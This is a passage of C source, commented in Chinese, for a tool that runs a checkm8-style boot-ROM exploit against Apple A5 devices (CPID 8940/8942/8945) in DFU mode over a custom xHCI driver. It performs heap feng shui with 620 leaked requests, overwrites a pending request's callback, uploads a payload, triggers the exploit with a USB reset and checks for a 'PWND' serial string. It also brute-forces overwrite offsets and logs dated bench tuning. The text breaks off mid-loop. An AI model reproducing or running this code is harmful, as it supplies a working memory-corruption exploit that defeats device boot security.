    unsigned long settle = getenv("A5X_SETTLE_MS") ? strtoul(getenv("A5X_SETTLE_MS"), NULL, 10) : 0;
    int noRebuild = getenv("A5MATE_NO_REBUILD") != NULL;

    ser[0] = 0;
    die[0] = port; die[1] = 0x103;

    if (settle) { printf("  settle %lums\n", settle); Sleep((DWORD)settle); }
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser[0] ? ser : "(读不到)");
    if (!strstr(ser, "CPID:8942")) { printf("  不是 8942，停手\n"); return 1; }
    if (strstr(ser, "PWND:[")) { printf("  已经 pwned\n"); return 0; }

    /* 对齐 Arduino/a5mate：保持地址 0（BSR=1）、传输后不 Reset EP（保 toggle） */
    {
        unsigned long f = 1, v = 1;
        ioctl(IMAG_XHCI_SETFLAGS, &f, sizeof(f), NULL, 0, NULL);
        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
    }

    /* ---- 1. halt(02/03) + 620 x leak + no_leak ----
       12-23/24 实测：halt 必须走同步（STALL -> cc=6）；改成 raw noStatus 会得到
       cc=27 并把 EP0 弄脏，后面的 no_leak / GET_STATUS 全变 0xFFFF0020 超时。 */
    printf("[1] halt + %d leak + no_leak\n", leaks);
    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("  halt(02/03) cc=%lu\n", cc);

    if (!noRebuild) {
        /* STALL 后 EP0 在主机侧停在 Halted；重建 slot（纯主机侧，不发总线复位） */
        unsigned long d6[2] = { 0, 0 };
        int r = ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
        printf("  rebuild rc=%d slot=%lu\n", r, d6[0]);
        Sleep(200);
    }

    {
        int nost = getenv("A5MATE_LEAK_NOSTATUS") != NULL;
        int n1 = 0, nstop = 0, nshort = 0, nother = 0;
        if (nost) { g_asyncNoStatus = 1; g_asyncDataLen = 64; g_asyncSetupDelay = 0; }
        else      { g_asyncSetupDelay = gap; }
        for (i = 0; i < leaks; i++) {
            sent = 0;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 1500, &sent);
            if (cc == 1) n1++;
            else if (cc == 26) nstop++;
            else if (cc == 13) nshort++;
            else nother++;
            if ((i % 200) == 199)
                printf("  leak %d/%d（数据 %d stopped %d short %d 其它 %d）\n",
                       i + 1, leaks, n1, nstop, nshort, nother);
        }
        printf("  leak 完成：数据 %d stopped %d short %d 其它 %d\n", n1, nstop, nshort, nother);
        g_asyncSetupDelay = 0; g_asyncNoStatus = 0; g_asyncDataLen = 0;
    }

    /* no_leak: 半截 GET_DESCRIPTOR(0x81)（64B IN，不补 status）-> 请求留在队列 */
    g_asyncDataLen = 64; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
    cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, padWait, &sent);
    g_asyncDataLen = 0; g_asyncNoStatus = 0;
    printf("  no_leak cc=%lu sent=%lu\n", cc, sent);

    /* ---- 2. USB reset（heap_feng_shui -> set_global_state） ---- */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep((DWORD)rst1);

    /* ---- 3. set global state ----
       12-18~12-24 实机验证：同步 21/01 w=0x40 d=0x40 + ZLP + GET_STATUS×2
       把状态 5 -> 6 -> 7 -> 8；raw noStatus 之后同步传输会 0xFFFF0020 超时。 */
    printf("[2] global state\n");
    memset(data, 0xCC, 0x80);
    do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x40, 1500, &cc);
    printf("  21/01 w=0x40 cc=%lu\n", cc);
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("  zlp cc=%lu\n", cc);
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
    printf("  gs1 cc=%lu state=%u\n", cc, buf[4]);
    ZeroMemory(buf, sizeof(buf));
    do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
    printf("  gs2 cc=%lu state=%u\n", cc, buf[4]);

    /* 大包：21/01 w=0x680，只发 25 包 = 0x640（无 status）-> 复位打断 */
    memset(data, 0xCC, sizeof(data));
    cc = submit_ctrl(0x21, 1, 0, 0, 0x680, data, 0x640);
    printf("  big submit cc=%lu\n", cc);
    Sleep(60);

    /* ---- 4. USB reset：DFU 退出 -> boot 解析 -> 重入，等重枚举 ----
       a5mate reset_default：SecureROM 退出时会短暂 detach，观察重挂后等 200ms
       再发一次总线复位（仿真里 reset3 也做了同样的第二次复位）。 */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep((DWORD)rst2);
    if (!getenv("A5MATE_NO_RESET2B")) {
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(rst1);
    }

    /* ---- 5. heap occupation ---- */
    if (!getenv("A5MATE_SKIP_STAGE3")) {
        printf("[3] heap occupation\n");
        g_asyncDataLen = 64; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
        cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, padWait, &sent);
        g_asyncDataLen = 0; g_asyncNoStatus = 0;
        printf("  no_leak2 cc=%lu sent=%lu\n", cc, sent);

        {
            static unsigned char ovr_buf[0x40];
            memcpy(ovr_buf, g_a5_overwrite, 0x40);
            if (getenv("A5MATE_OVR_RET")) {
                /* callback 指到 ROM 里一条 thumb bx lr (0x2E5C|1)：无害返回，
                   只验证 overwrite 是否写中活着的请求对象 */
                ovr_buf[0x34] = 0x5D; ovr_buf[0x35] = 0x2E; ovr_buf[0x36] = 0x00; ovr_buf[0x37] = 0x00;
                printf("  [A5MATE_OVR_RET] callback -> 0x00002E5D (bx lr)\n");
            }
            g_asyncDataLen = 0x40; g_asyncNoStatus = 1;
            cc = async_ctrl(0x00, 0, 0, 0, 0x40, ovr_buf, 1500, &sent);
        }
        g_asyncDataLen = 0; g_asyncNoStatus = 0;
        printf("  overwrite sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);

        if (!getenv("A5MATE_SKIP_PAYLOAD") && getenv("A5MATE_MARKER")) {
            g_asyncDataLen = 0x40; g_asyncNoStatus = 1;
            cc = async_ctrl(0x21, 1, 0, 0, 0x40, g_a5_marker64, 6000, &sent);
            g_asyncDataLen = 0; g_asyncNoStatus = 0;
            printf("  marker sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
        } else if (!getenv("A5MATE_SKIP_PAYLOAD")) {
            if (getenv("A5MATE_SYNC_PAYLOAD")) {
                /* 跟 stage2 的 dn64 一样走带 status 阶段的同步控制写 */
                static unsigned char sdata[0x1000];
                memset(sdata, 0xCC, sizeof(sdata));
                memcpy(sdata, payload, 640);
                cc = 0;
                do_ctrl_out_ex(0x21, 1, 0, 0, 0x280, sdata, 640, 3000, &cc);
                printf("  payload(sync/status) cc=%lu\n", cc);
            } else {
                g_asyncDataLen = 640; g_asyncNoStatus = 1;
                cc = async_ctrl(0x21, 1, 0, 0, 0x280, payload, 6000, &sent);
                g_asyncDataLen = 0; g_asyncNoStatus = 0;
                printf("  payload sent=%lu cc=%lu resid=0x%lX\n", sent, cc, g_lastResid);
            }
        } else {
            printf("  [A5MATE_SKIP_PAYLOAD] 跳过 payload（只 overwrite 就触发）\n");
        }
        if (getenv("A5MATE_STATE_CHECK")) {
            /* raw 异步读 GET_STATUS（同步 do_ctrl 在 raw 传输之后会 0xFFFF0020 超时）：
               DFU 处理器会把 6 字节状态写进 io_buf 并经 0x7608 排一个 0x80 IN 请求。 */
            g_asyncDataLen = 6; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
            cc = async_ctrl(0xA1, 3, 0, 0, 6, NULL, 1500, &sent);
            g_asyncDataLen = 0; g_asyncNoStatus = 0;
            printf("  [STATE_CHECK] raw GET_STATUS cc=%lu sent=%lu data=%02X %02X %02X %02X %02X %02X state=%u\n",
                   cc, sent, g_a5LastData[0], g_a5LastData[1], g_a5LastData[2],
                   g_a5LastData[3], g_a5LastData[4], g_a5LastData[5], g_a5LastData[4]);
            return 7;   /* 探针模式：不触发复位，保留设备 */
        }
    } else {
        printf("[3] [A5MATE_SKIP_STAGE3] 跳过整个 stage3（不 no_leak2/overwrite/payload）直接触发\n");
    }

    /* ---- 6. 触发：USB 复位 -> 取消 EP0 挂起请求 -> 被改写的 callback ---- */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);

    if (getenv("A5MATE_NO_POST_READ")) {
        /* 触发后不要自动读串号：标记类实验里 iSerialNumber 可能被改成不存在的槽位，
           再去请求那个字符串描述符会把设备弄挂，后面 pwnchk 连 dd 都读不到。 */
        printf("  [A5MATE_NO_POST_READ] 触发后不读串号，直接返回\n");
        return 7;
    }
    for (i = 0; i < 3; i++) {
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        if (strstr(ser, "PWND")) { printf("  >>> PWND OK: %s\n", ser); return 0; }
        if (ser[0]) break;
        Sleep(150);
    }
    printf("  after trigger: %s\n", ser[0] ? ser : "(读不到)");
    return 7;
}

/* a5try <port>：单次尝试（独立进程）。K/P 由 A5X_TRY_K / A5X_TRY_P 给。
   读完串号后直接做一次完整 (K,P) 尝试；是否 PWND 由随后的 pwnchk/a5re 新进程确认。 */
static int a5x_try_cmd(unsigned long port)
{
    unsigned long die[2];
    unsigned long K = getenv("A5X_TRY_K") ? strtoul(getenv("A5X_TRY_K"), NULL, 10) : 25;
    int pads = getenv("A5X_TRY_P") ? atoi(getenv("A5X_TRY_P")) : 1;
    char ser[256];

    if (getenv("A5X_SKIPRESET")) {
        unsigned long f = 1;
        ioctl(IMAG_XHCI_SETFLAGS, &f, sizeof(f), NULL, 0, NULL);
    }
    if (getenv("A5X_BARE")) {
        unsigned long v = 1;
        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
    }
    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("[a5try] 尝试前串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND")) { printf("[a5try] 已经 PWND\n"); return 0; }

    printf("[a5try] === K=%lu P=%d ===\n", K, pads);
    return a5x_try_once(K, pads, 1) ? 0 : 7;
}

static int a5x_scan_list(const char *list)
{
    char copy[256];
    char *tok;
    int n = 0, hit = 0;
    strncpy(copy, list, sizeof(copy) - 1);
    copy[sizeof(copy) - 1] = 0;
    printf("[SCAN] list=\"%s\"\n", copy);
    for (tok = strtok(copy, ","); tok && !hit; tok = strtok(NULL, ",")) {
        unsigned long K;
        int pads = 1;                 /* 默认 1 个 hs：对应参考的 no_leak 挂起请求 */
        char *colon;
        while (*tok == ' ') tok++;
        colon = strchr(tok, ':');
        if (colon) {
            *colon = 0;
            pads = atoi(colon + 1);
        }
        K = strtoul(tok, NULL, 10);
        if (K > 31) { printf("[SCAN] K=%lu 超范围(<=31)\n", K); continue; }
        n++;
        printf("[SCAN] === attempt #%d: K=%lu (overwrite@old_io+0x%lX, W=0x%lX) P=%d ===\n",
               n, K, K * 0x40, (K + 1) * 0x40, pads);
        hit = a5x_try_once(K, pads, 1);
        if (hit) break;
    }
    printf("[SCAN] 结束：%s（共 %d 次）\n", hit ? "命中 PWND" : "未命中", n);
    return hit ? 0 : 7;
}

static int a5x_pwn(unsigned long port)
{
    unsigned long die[2], cc = 0;
    unsigned char buf[0x100];
    unsigned char data[0x800];
    char ser[256];
    int i, ok;
    const unsigned char *payload = g_a5_payload_8940;
    int padding = g_a5_padding_8940;
    const char *cpuname = "8940";
    int skipPre = getenv("A5X_SKIP_PRECHECK") != NULL;

    ser[0] = 0;   /* skipPre 时不读串号，避免用未初始化内容参与 strstr */
    die[0] = port; die[1] = 0x103;
    if (getenv("A5X_IPWNDFU")) return a5x_ipwndfu(port);

    /* a5mate_initial_settle：参考实现在第一次总线复位前空等 3 秒
       （Arduino 三次 500ms 亮灭）。默认 0，用 A5X_SETTLE_MS=3000 对齐。 */
    if (getenv("A5X_SETTLE_MS")) {
        unsigned long ms = strtoul(getenv("A5X_SETTLE_MS"), NULL, 10);
        if (ms) { printf("  settle %lums 后开始...\n", ms); Sleep((DWORD)ms); }
    }

    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    /* A5X_PRE_GETDESC：模拟参考 sketch 在阶段1前做的那一笔
       GET_DESCRIPTOR(device,18B)（is_apple_dfu 检查）。
       放在 SETFLAGS/SkipResetEp 之前，保证 EP0 处于可恢复状态。 */
    if (getenv("A5X_PRE_GETDESC")) {
        unsigned char db[32];
        int pk;
        for (pk = 0; pk < 4; pk++) {
            ZeroMemory(db, sizeof(db));
            cc = 0;
            do_ctrl(0x80, 6, 0x0100, 0, 18, db, &cc);
            if (cc == 1 || cc == 13) break;
            Sleep(50);
        }
        printf("  [PRE-GETDESC] GET_DESCRIPTOR(device,18) cc=%lu tries=%d\n", cc, pk + 1);
    }
    if (!skipPre) {
        read_serial(ser, sizeof(ser));
        printf("  dev: %s\n", ser[0] ? ser : "(读不到)");
        if (strstr(ser, "PWND:[")) { printf("  已经 pwned\n"); return 0; }
    } else {
        /* 裸模式（BSR=1）下插槽停在 Default，同步控制传输结束时的 Reset EP /
           SetTRDeq 有被拒的风险；干净 DFU 由用户保证时可直接跳过预检，
           芯片型号靠 A5X_FORCE_8942 指定。 */
        printf("  A5X_SKIP_PRECHECK=1：跳过读串号与起始状态预检（假定设备为干净 DFU）\n");
    }

    tlog_open();
    tlog_mark("start");

    /* A5X_SKIPRESET=1：传输结束后不 Reset EP，保留主机侧数据 toggle。
       这是 Arduino 的行为 —— 它从不重置端点，而 Reset EP 会把主机 toggle 打回
       DATA0，设备若还停在 DATA1 就会把后续包当重复包丢掉。 */
    if (getenv("A5X_SKIPRESET")) {
        unsigned long f = 1;
        int rc = ioctl(IMAG_XHCI_SETFLAGS, &f, sizeof(f), NULL, 0, NULL);
        printf("  SkipResetEp=%lu %s\n", f, rc == 0 ? "已开启" : "设置失败");
    }

    /* 预检 + 自愈：干净设备进 DFU 后停在 2(idle)。
       上一轮失败会把它留在 5(dnload-idle) / 7(manifest) / 8(wait-reset)，
       此时直接跑出来的数据全是废的。先试一次自愈（ZLP 收尾 → 端口复位），
       还不回 2 就退出，别浪费一整轮。 */
    if (!skipPre) {
        int st0 = a7_dfu_state(), k;
        printf("  起始状态=%d %s\n", st0, st0 == 2 ? "(干净)" : "(需要自愈)");
        if (st0 != 2) {
            unsigned long oldto = g_ctrl_to;
            g_ctrl_to = 300;                               /* 自愈期间别等 1.5 秒 */
            /* 先试端口复位（最快）；不行再 ZLP 收尾 + 再复位 */
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(400);
            st0 = a7_dfu_state();
            if (st0 != 2) {
                do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);  /* 零长度收尾 → manifest */
                Sleep(300);
                for (k = 0; k < 4; k++) {
                    st0 = a7_dfu_state();
                    if (st0 == 8 || st0 == 2) break;
                    Sleep(80);
                }
                if (st0 != 2) {
                    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
                    Sleep(400);
                    st0 = a7_dfu_state();
                }
            }
            g_ctrl_to = oldto;
            printf("  自愈后状态=%d\n", st0);
            if (st0 != 2) {
                printf("  ✗ 自愈失败，请重新进 DFU 再跑（本轮直接退出）\n");
                return 5;
            }
        }
    }

    /* A5X_BARE=1：裸模式（BSR=1），设备不出地址，和 Arduino 的 addr=0 一致。
       这种模式插槽停在 Default，STALL 之后只能用 rebuild 救，不能用 Reset EP。 */
    if (getenv("A5X_BARE")) {
        unsigned long v = 1;
        int r = ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        printf("  BSR=1（裸模式）rc=%d\n", r);
    }

    /* 自愈（端口复位）之前读的串号可能为空 —— 复位后设备才稳定。
       重读一次；这次读到 8942 就不会误用 8940 的 payload/padding。 */
    if (!skipPre && (!ser[0] || !strstr(ser, "CPID:"))) {
        read_serial(ser, sizeof(ser));
        printf("  自愈后重读 dev: %s\n", ser[0] ? ser : "(仍读不到)");
    }

    /* 按 CPID 选 payload / padding（与 constants.h 一致） */
    if (strstr(ser, "8942"))      { payload = g_a5_payload_8942; padding = g_a5_padding_8942; cpuname = "8942"; }
    else if (strstr(ser, "8945")) { payload = g_a5_payload_8945; padding = g_a5_padding_8945; cpuname = "8945"; }
    else if (strstr(ser, "8940")) { cpuname = "8940"; }
    if (getenv("A5X_FORCE_8942")) {
        payload = g_a5_payload_8942; padding = g_a5_padding_8942; cpuname = "8942(forced)";
    }
    printf("  芯片 %s，padding=0x%X\n", cpuname, padding);

    /* ---------------- 阶段 1：heap feng-shui ---------------- */
    tlog_mark("A5-1");
    printf("[1/3] stall + 620 次泄漏\n");
    if (getenv("A5X_NOSTALL")) {
        printf("      跳过 stall(02/03)\n");
    } else {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("      stall(02/03) cc=%lu\n", cc);
        if (getenv("A5X_REBUILD")) {
            /* STALL 之后 EP0 停在 Halted，Default 状态的插槽不接受 Reset EP /
               Set TR Deq，硬件就不再消费 EP0 环 —— 表现是此后全部无事件超时。
               唯一可靠的办法是把插槽拆了重建；裸模式下设备侧看不到任何变化。 */
            unsigned long d6[2] = { 0, 0 };
            int r = ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
            printf("      rebuild rc=%d slot=%lu st=%lu\n", r, d6[0], d6[1]);
            Sleep(200);
        } else if (getenv("A5X_RESET_AFTER_STALL")) {
            /* stall 已经把 EP0 打死；端口复位能救活它，而 SRAM（堆）不受影响。
               这是"既要 stall 的堆效果、又不想被 halt 卡住"的中间路线。 */
            tlog_mark("reset-after-stall");
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(400);
            printf("      复位后状态=%d\n", a7_dfu_state());
        }
    }
    ok = 0;
    if (getenv("A5X_NO_LEAK")) {
        printf("      [SKIP] 跳过 620 次泄漏（二分用）\n");
    } else {
    {
        /* 参考实现的 IN 全是 NAK：泄漏的作用是"SED 触发分配"，不是读到数据。
           Arduino 发完 SETUP 打一个 IN token，NAK 就走；我们用短超时模拟，
           并且**不因失败中断**——620 次必须发满。 */
        unsigned long oldto = g_ctrl_to;
        int n1 = 0;
        const char *ge = getenv("A5X_LEAK_GAP");
        unsigned long gap = ge ? strtoul(ge, NULL, 0) : 0;
        g_ctrl_to = 20;
        if (gap) {
            /* 复现 Arduino 的 SETUP→IN 间隙（参考 trace 里是 ~12ms）。
               用异步原语：SETUP 开门铃 → 等 gap → 推 IN → 再等一会儿收结果。 */
            printf("      泄漏用异步，SETUP→IN 间隙 %luµs\n", gap);
            g_asyncSetupDelay = gap;
            /* 注意：不能把 IN 长度改成 64 去"只读一包"（2026-12-13 实测）。
               SETUP 声明 wLength=0x80 却只读 64，设备侧会留一个未完成的数据阶段，
               紧接着的 no_leak 就报 cc=0xFFFF0020，整轮作废。
               AVR 能这么干是因为它逐包手动控制，xHCI 的 TD 必须走完整。 */
            int nstop = 0, nshort = 0, nother = 0;
            for (i = 0; i < 620; i++) {
                unsigned long sent = 0;
                cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 1500, &sent);
                if (cc == 1) { ok++; n1++; }
                else if (cc == 26) nstop++;
                else if (cc == 13) nshort++;
                else nother++;
                if ((i % 200) == 199) printf("      %d/620（数据 %d  stopped %d  short %d  其它 %d）\n",
                                             i + 1, n1, nstop, nshort, nother);
            }
            g_asyncSetupDelay = 0;
        } else {
            for (i = 0; i < 620; i++) {
                ZeroMemory(buf, sizeof(buf));
                do_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, buf, &cc);
                if (cc == 1) { ok++; n1++; }
                if ((i % 200) == 199) printf("      %d/620（其中有数据 %d）\n", i + 1, n1);
            }
        }
        g_ctrl_to = oldto;
    }
    }
    if (!getenv("A5X_NO_LEAK"))
        printf("      泄漏完成：发满 620 次，收到数据 %d 次\n", ok);
    ZeroMemory(buf, sizeof(buf));
    {
        /* 参考实现的 stall(02/03) 是 SET_FEATURE(HALT, EP0-IN)：设备侧 EP0 IN
           被"停住"，所以 620 次 leak 和后面的 no_leak(0x81)，IN token 全部 NAK
           （朋友的成功 trace 里 no_leak 就是 rc=4 / 12ms 超时）。
           而 A5X_RESET_AFTER_STALL 的端口复位会把设备 EP0 IN 也救活 ——
           那是我们主机侧自己需要的补救，但改变了设备状态：no_leak 变成 cc=1。
           2026-12-18：两种模式分开判：
             - 设了 A5X_RESET_AFTER_STALL：保持旧判据 cc==1；
             - 没设（对齐参考，stall 后不复位端口）：no_leak 超时/NAK 属正常。 */
        int resetAfterStall = getenv("A5X_RESET_AFTER_STALL") != NULL;
        unsigned long oldto2 = g_ctrl_to;
        if (getenv("A5X_RAW_NOLEAK")) {
            /* 对齐参考 sketch：阶段1末尾的 no_leak 只发 1 次 SETUP + IN(64B)，
               不重试也不做 EP0 Recover（同步 do_ctrl 会在 NAK 后重试 4 次、
               多建/多删堆上请求对象，把阶段2前的堆前态搞偏）。 */
            unsigned long sent = 0;
            unsigned long dly = getenv("A5X_PAD_WAIT") ? strtoul(getenv("A5X_PAD_WAIT"), NULL, 10) : 1000;
            unsigned char *ld = (unsigned char *)g_a5LastData;
            g_asyncDataLen = 64; g_asyncSetupDelay = 0; g_asyncNoStatus = 1;
            cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, NULL, dly, &sent);
            g_asyncDataLen = 0; g_asyncNoStatus = 0;
            printf("      no_leak(raw) cc=%lu sent=%lu data=%02X %02X %02X %02X\n",
                   cc, sent, ld[0], ld[1], ld[2], ld[3]);
        } else {
            if (!resetAfterStall) g_ctrl_to = 60;   /* 只等 60ms 判断 NAK，别浪费时间 */
            cc = 0;
            do_ctrl(0x80, 6, 0x0304, 0x040A, 0x81, buf, &cc);
            g_ctrl_to = oldto2;
            printf("      no_leak cc=%lu%s\n", cc,
                   (!resetAfterStall && cc != 1) ? "（参考实现同样是 NAK，符合预期）" : "");
        }

        if (!getenv("A5X_RAW_NOLEAK") && resetAfterStall && cc != 1) {
            printf("      ✗ EP0 不健康（no_leak cc=%lu，期望 1）—— 本轮作废\n", cc);
            printf("      请把设备断电重启，重新手动进 DFU 后再跑。\n");
            return 6;
        }
    }

    /* 参考实现（checkm8-a5.ino 主循环）在 heap_feng_shui 返回后调
       Usb.setUsbTaskState(RESET_DEVICE) 做一次 USB 总线复位再重新枚举。
       620 次 leak 每条都只发了 SETUP + IN 就丢下，设备侧还挂着半截控制传输；
       不复位直接进阶段 2，第一条 21/01 w=0x40 会一直等不到完成事件
       （2026-12-17 实测：cc=0xFFFF0020，随后 GET_STATUS 全部超时）。 */
    if (!getenv("A5X_NO_STAGE_RESET")) {
        printf("      USB reset（heap_feng_shui → set_global_state）\n");
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        a5x_reset_wait_ms();
    }

    /* 只做阶段 1（堆风水），做完退出。后续用独立进程 a5try 逐个 (K,P) 尝试，
       每次进程都重新 INIT xHC（async 无 Status 传输会把同进程的同步 EP0 搞僵，
       开新进程最干净），设备侧堆状态一直保留在 SRAM 里。 */
    if (getenv("A5X_STOP_AFTER_STAGE1")) {
        printf("[STAGES] 阶段1完成并复位，退出（堆状态留在设备上）\n");
        return 0;
    }

    /* 扫描模式：阶段 1 完成后，按 A5X_SCAN_LIST 逐个 (K,P) 跑完整"阶段 2+3+触发"循环 */
    if (getenv("A5X_SCAN_LIST")) {
        return a5x_scan_list(getenv("A5X_SCAN_LIST"));
    }

    /* 整轮参数化尝试：阶段1（刚完成并复位）后直接跑 a5x_try_once(K,P)
       （含阶段2/3/触发）。每组一次完整流程，保证 heap 状态可复现。 */
    if (getenv("A5X_TRY_K")) {
        unsigned long K = strtoul(getenv("A5X_TRY_K"), NULL, 10);
        int pads = getenv("A5X_TRY_P") ? atoi(getenv("A5X_TRY_P")) : 1;
        printf("[FULLTRY] 阶段1完成并复位，执行参数化尝试 K=%lu P=%d\n", K, pads);
        return a5x_try_once(K, pads, 1) ? 0 : 7;
    }

    /* ---------------- 阶段 2：set global state ---------------- */
    tlog_mark("A5-2");
    printf("[2/3] set global state\n");
    ZeroMemory(data, sizeof(data));
    memset(data, 0xCC, 0x80);
    cc = 0;
    if (getenv("A5X_S2_SPLIT")) {
        /* 原版形态：21/01 wLength=0x40 发 2×64B（第 2 包超出 wLength）。
           之前整条 TD 连续发时第 2 包总被设备 NAK；这里用 split 让 xHC
           在第 1 包后停住，等 A5X_S2_SPLIT_DELAY（默认 500µs）再补第 2 包。 */
        unsigned long sent2 = 0;
        unsigned long dly = getenv("A5X_S2_SPLIT_DELAY") ? strtoul(getenv("A5X_S2_SPLIT_DELAY"), NULL, 10) : 500;
        memset(data, 0xCC, 0x80);
        g_asyncDataLen = 0x80; g_asyncSetupDelay = 0;
        g_asyncSplitLen = 0x40; g_asyncSplitDelayUs = dly;
        cc = async_ctrl(0x21, 1, 0, 0, 0x40, data, 1500, &sent2);
        g_asyncDataLen = 0; g_asyncSplitLen = 0; g_asyncSplitDelayUs = 0;
        printf("      21/01 w=0x40 发2包(分段 %luus) cc=%lu sent=0x%lX resid=0x%lX\n",
               dly, cc, sent2, g_lastResid);
    } else if (getenv("A5X_S2_COMPLIANT")) {
        /* 只发 1 个 0x40 包（wLength 与数据等长，合规）。
           参考实现的第 2 个 0x40 包在设备侧被忽略（第 1 个包就已让设备完成
           DNLOAD：rcvd==length），所以状态等价：state→5、offset=0x40。
           2026-12-18 实测：2 包形态（128/64）在 xHC 上会卡在第 2 个包，
           所以用合规形态替代，验证后续流程能否走通。 */
        do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x40, 1500, &cc);
        if (getenv("A5X_S2_PROBE"))
            printf("      21/01 w=0x40 发1包(合规) cc=%lu  状态=%d\n", cc, a7_dfu_state());
        else
            printf("      21/01 w=0x40 发1包(合规) cc=%lu\n", cc);
    } else {
        do_ctrl_out_ex(0x21, 1, 0, 0, 0x40, data, 0x80, 1500, &cc);
        if (getenv("A5X_S2_PROBE"))
            printf("      21/01 w=0x40 发2包 cc=%lu  状态=%d\n", cc, a7_dfu_state());
        else
            printf("      21/01 w=0x40 发2包 cc=%lu\n", cc);
    }

    if (getenv("A5X_BIG_FIRST")) {
        /* 在 ZLP 之前（设备还在状态 5）把那一笔大 DNLOAD 发完。
           此时设备把它当正常下载收下，不会挂死；堆分配的效果一样。 */
        cc = 0;
        do_ctrl_out_ex(0x21, 1, 0, 0, padding + 0x40, data, padding + 0x40, 2000, &cc);
        printf("      [BIG-FIRST] 21/01 w=0x%X 26包 cc=%lu  状态=%d\n",
               padding + 0x40, cc, a7_dfu_state());
    }

    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    if (!getenv("A5X_FAST3") && !getenv("A5X_FAST_BIG_ASYNC")) {
        printf("      ZLP cc=%lu  状态=%d（期望 7）\n", cc, a7_dfu_state());
    }

    if (getenv("A5X_FAST_BIG_ASYNC")) {
        /* 参考实现的顺序是：ZLP → GET_STATUS #1 → GET_STATUS #2 → 大包 SETUP。
           我们之前把这两次读放在大包【之后】，顺序反了。
           这里只用 do_ctrl 读两次、状态值直接取响应第 5 字节（st[4]），
           不再调 a7_dfu_state()——那个函数自己会多发一次 GET_STATUS。 */
        if (!getenv("A5X_NO_PRE_GS")) {
            /* 读几次可配：状态是随时间从 5→6→7 推进的，读得越多越靠后。
               实测状态 7 时大包发不出去（cc=27/sent=0），状态 6 时能发，
               所以这个次数直接决定大包成败。 */
            int gsn = getenv("A5X_GS_COUNT") ? atoi(getenv("A5X_GS_COUNT")) : 2;
            int gi;
            for (gi = 0; gi < gsn; gi++) {
                ZeroMemory(buf, sizeof(buf));
                do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
                printf("      get status #%d（大包前）cc=%lu 状态=%u\n", gi + 1, cc, buf[4]);
            }
        }

        /* 抓包：GET_STATUS #2 → 大包 SETUP 之间还有 1304µs */
        busy_us(1300);

        unsigned long sent = 0;
        /* 发送窗口：参考抓包里 26 个 64B 包每包间隔 ~1ms，合计 ~26ms。
           窗口给短了，Stop Endpoint 会在硬件发完之前把它掐掉 —— 表现就是
           cc=27(Stopped-Length-Invalid) 且 sent=0，一个字节都没上线。 */
        unsigned long win = getenv("A5X_BIG_WINDOW") ? strtoul(getenv("A5X_BIG_WINDOW"), NULL, 10) : 5000;

        if (getenv("A5X_A6STYLE")) {
            /* ---- 照 A6 g_setup()（唯一稳定 pwn 的那条路径）----
               A6 要的不是"发满"，而是【发不满】：
                 发 wLength → 若 sent < padding → 用 00/00 补到 padding
                 → 补发必须 STALL(cc=6)，那才是命中溢出点；发满了就算失败、重试。
               我们之前一直加长窗口让它发满，方向正好相反。 */
            int k6, hit6 = 0;
            unsigned long tmo6 = getenv("A5X_A6_TMO") ? strtoul(getenv("A5X_A6_TMO"), NULL, 10) : 4000;
            for (k6 = 0; k6 < 20 && !hit6; k6++) {
                unsigned long s6 = 0, c6 = 0;
                cc = async_ctrl(0x21, 1, 0, 0, padding + 0x40, data, tmo6, &s6);
                printf("      [A6] #%d w=0x%X sent=0x%lX cc=%lu\n", k6 + 1, padding + 0x40, s6, cc);
                if (s6 < (unsigned long)padding) {
